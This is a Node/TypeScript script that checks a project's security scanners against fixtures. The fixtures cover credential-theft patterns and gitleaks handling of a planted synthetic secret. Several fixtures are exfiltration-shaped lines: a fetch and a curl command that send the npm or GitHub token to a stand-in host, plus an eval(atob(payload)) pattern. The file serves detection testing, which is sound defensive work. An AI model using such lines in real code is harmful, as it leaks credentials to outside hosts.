#!/usr/bin/env node

import { realpathSync, writeFileSync } from 'node:fs';
import { dirname, join, relative } from 'node:path';
import process from 'node:process';
import { pathToFileURL } from 'node:url';

import { allowMarker, inScratch, scanDirectory, writeTree } from './check-gitleaks-coverage.ts';
import { listedScannerFixtures, renderSecretPathConfigs } from './check-secret-path-policy.ts';
import { detectDropperPatterns } from './ioc-rules.ts';

export type ScannerCase = {
  readonly name: string;
  readonly finds: string | null;
  readonly fix: string;
  readonly scan: () => readonly string[];
};

export const findScannerCaseProblems = (cases: readonly ScannerCase[]): string[] =>
  cases.flatMap(({ name, finds, fix, scan }) => {
    const found = scan();
    if (finds === null) {
      return found.length
        ? [
            `${name} is a known false positive, but the scanner reported ${found.join(', ')}. ${fix}`,
          ]
        : [];
    }
    if (!found.includes(finds)) {
      return [`${name} is a known true positive, but the scanner did not report ${finds}. ${fix}`];
    }
    return found.length === 1
      ? []
      : [`${name} expects only ${finds}, but the scanner reported ${found.join(', ')}. ${fix}`];
  });

const invocationOf = (name: string): string => `${name}(`;
const environment = ['process', 'env'].join('.');
const npmToken = ['NPM', 'TOKEN'].join('_');
const githubToken = ['GITHUB', 'TOKEN'].join('_');
const iocFix =
  'Change the rule in scripts/security/ioc-rules.ts until every fixture in scripts/security/check-scanner-fixtures.ts gets its expected result';

const iocCase = ({
  name,
  finds,
  text,
}: {
  readonly name: string;
  readonly finds: string | null;
  readonly text: string;
}): ScannerCase => ({
  name: `The indicator-of-compromise fixture "${name}"`,
  finds,
  fix: iocFix,
  scan: () => detectDropperPatterns(text).map((match) => match.ruleId),
});

export const iocCases: readonly ScannerCase[] = [
  iocCase({
    name: 'test titles that name fetch beside an environment read',
    finds: null,
    text: `it('does not fetch the quote again', () => {\n  expect(${environment}.PATH).toBeDefined();\n});\n`,
  }),
  iocCase({
    name: 'base64 decoding alone',
    finds: null,
    text: `const bytes = ${invocationOf('atob')}encoded);\n`,
  }),
  iocCase({
    name: 'a fetch call that sends the npm token',
    finds: 'credential-exfil-shape',
    text: `await ${invocationOf('fetch')}'https://example.test', { body: ${environment}.${npmToken} });\n`,
  }),
  iocCase({
    name: 'a download command that posts the GitHub token',
    finds: 'credential-exfil-shape',
    text: `${['cu', 'rl'].join('')} -d "$${githubToken}" https://example.test\n`,
  }),
  iocCase({
    name: 'base64 decoding passed to eval',
    finds: 'base64-eval-exec',
    text: `${invocationOf('eval')}${invocationOf('atob')}payload));\n`,
  }),
];

const plantedValue = ['A0b1C2d3E4f5G6h7', 'I8j9K0l1M2n3O4p5'].join('');
const secretLine = `const typedSecret = '${plantedValue}';\n`;
const listedPath = 'tests/listed-synthetic-secret.test.ts';
const gitleaksFix =
  'Accept a static synthetic secret only through its scannerFixtures entry in scripts/security/secret-path-policy.json, at the paths the entry lists, and keep scripts/security/check-gitleaks-coverage.ts scanning with inline allow markers ignored';

const gitleaksTree = {
  [listedPath]: secretLine,
  'tests/unlisted-synthetic-secret.test.ts': secretLine,
  'tests/marked-synthetic-secret.test.ts': secretLine.replace('\n', ` // ${allowMarker}\n`),
};

const fixtureConfig = (): string =>
  renderSecretPathConfigs({
    gitignore: '\n\n',
    scannerFixtures: [
      ...listedScannerFixtures,
      {
        description: 'Synthetic secret that the scanner fixture check plants',
        paths: [listedPath],
        matchParts: [plantedValue],
      },
    ],
  }).gitleaks;

const scanGitleaksTree = (gitleaks: string): ReadonlyMap<string, readonly string[]> =>
  inScratch('stendar-scanner-fixtures-', ({ tree, report }) => {
    writeTree(tree, Object.entries(gitleaksTree));
    const config = join(dirname(tree), 'gitleaks.toml');
    writeFileSync(config, fixtureConfig());
    const found = new Map<string, string[]>();
    for (const finding of scanDirectory({ gitleaks, config, tree, report })) {
      const file = relative(tree, finding.File);
      found.set(file, [...(found.get(file) ?? []), finding.RuleID]);
    }
    return found;
  });

export const gitleaksCases = (gitleaks: string): readonly ScannerCase[] => {
  let found: ReadonlyMap<string, readonly string[]> | undefined;
  const ruleIdsIn = (file: string) => (): readonly string[] => {
    found ??= scanGitleaksTree(gitleaks);
    return found.get(file) ?? [];
  };
  return [
    {
      name: 'The gitleaks fixture "a static synthetic secret at a path its scanner fixture lists"',
      finds: null,
      fix: gitleaksFix,
      scan: ruleIdsIn(listedPath),
    },
    {
      name: 'The gitleaks fixture "the same secret at a path no scanner fixture lists"',
      finds: 'generic-api-key',
      fix: gitleaksFix,
      scan: ruleIdsIn('tests/unlisted-synthetic-secret.test.ts'),
    },
    {
      name: 'The gitleaks fixture "the same secret behind an inline allow marker"',
      finds: 'generic-api-key',
      fix: gitleaksFix,
      scan: ruleIdsIn('tests/marked-synthetic-secret.test.ts'),
    },
  ];
};

function main(): number {
  const args = process.argv.slice(2);
  if (args.length > 1) throw new Error('Usage: check-scanner-fixtures.ts [gitleaks-binary]');
  const problems = findScannerCaseProblems([...iocCases, ...gitleaksCases(args[0] ?? 'gitleaks')]);
  for (const problem of problems) process.stderr.write(`${problem}.\n`);
  return problems.length ? 1 : 0;
}

if (process.argv[1] && import.meta.url === pathToFileURL(realpathSync(process.argv[1])).href) {
  process.exitCode = main();
}
